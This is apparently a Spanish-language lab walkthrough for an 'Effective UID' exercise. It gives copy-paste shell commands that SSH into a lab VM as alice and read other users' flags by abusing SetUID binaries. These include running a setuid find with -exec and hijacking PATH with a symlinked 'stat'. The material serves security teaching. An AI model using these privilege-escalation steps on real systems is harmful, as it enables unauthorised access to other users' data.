# B2 - Effective UID

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`). Asumo que estás en `~/Descargas` en
> Kali (ahí tenés las claves). No hay nada precalculable offline.

---

## 1. Read

📍 **Kali, en `~/Descargas`**

```bash
chmod 0600 alice_ecdsa
ssh -p 2257 -i alice_ecdsa alice@10.168.192.7
```

📍 **Ya conectado como `alice@VM`**:

```bash
find / -user eve 2>/dev/null
# /usr/bin/evehelper
stat /usr/bin/evehelper
/usr/bin/evehelper alice_flag
```

---

## 2. SetUID

📍 **Seguís como `alice@VM`** (misma sesión del punto 1):

```bash
find / -user bob 2>/dev/null
stat /usr/sbin/show-local
# Access: (4755/-rwsr-xr-x)  Uid: (1001/bob)
/usr/sbin/show-local bob_flag
```

---

## 3. Exec

📍 **Seguís como `alice@VM`.** Necesitamos correr `./reveal_darleen_flag darleen_flag` con permisos de darleen:

```bash
find / -user darleen -type f -perm -u=s 2>/dev/null
# /usr/bin/find, /bin/tar

/usr/bin/find . -name "darleen_flag" -exec ./reveal_darleen_flag {} \;
```

---

## 4. Path Hacking

📍 **Kali, en `~/Descargas`** (podés reusar la sesión de alice si sigue abierta, o reconectar):

```bash
chmod 0600 alice_ecdsa
ssh -p 2257 -i alice_ecdsa alice@10.168.192.7
```

📍 **Ya conectado como `alice@VM`**:

```bash
find / -user charlie -type f -perm -u=s 2>/dev/null
# /home/charlie/my_stat

vi /home/charlie/my_stat.c
# hace execlp("stat", ...) -> busca "stat" en el PATH

ln -s /home/alice/reveal_charlie_flag ./stat
PATH=.:$PATH /home/charlie/my_stat /home/alice/charlie_flag
```
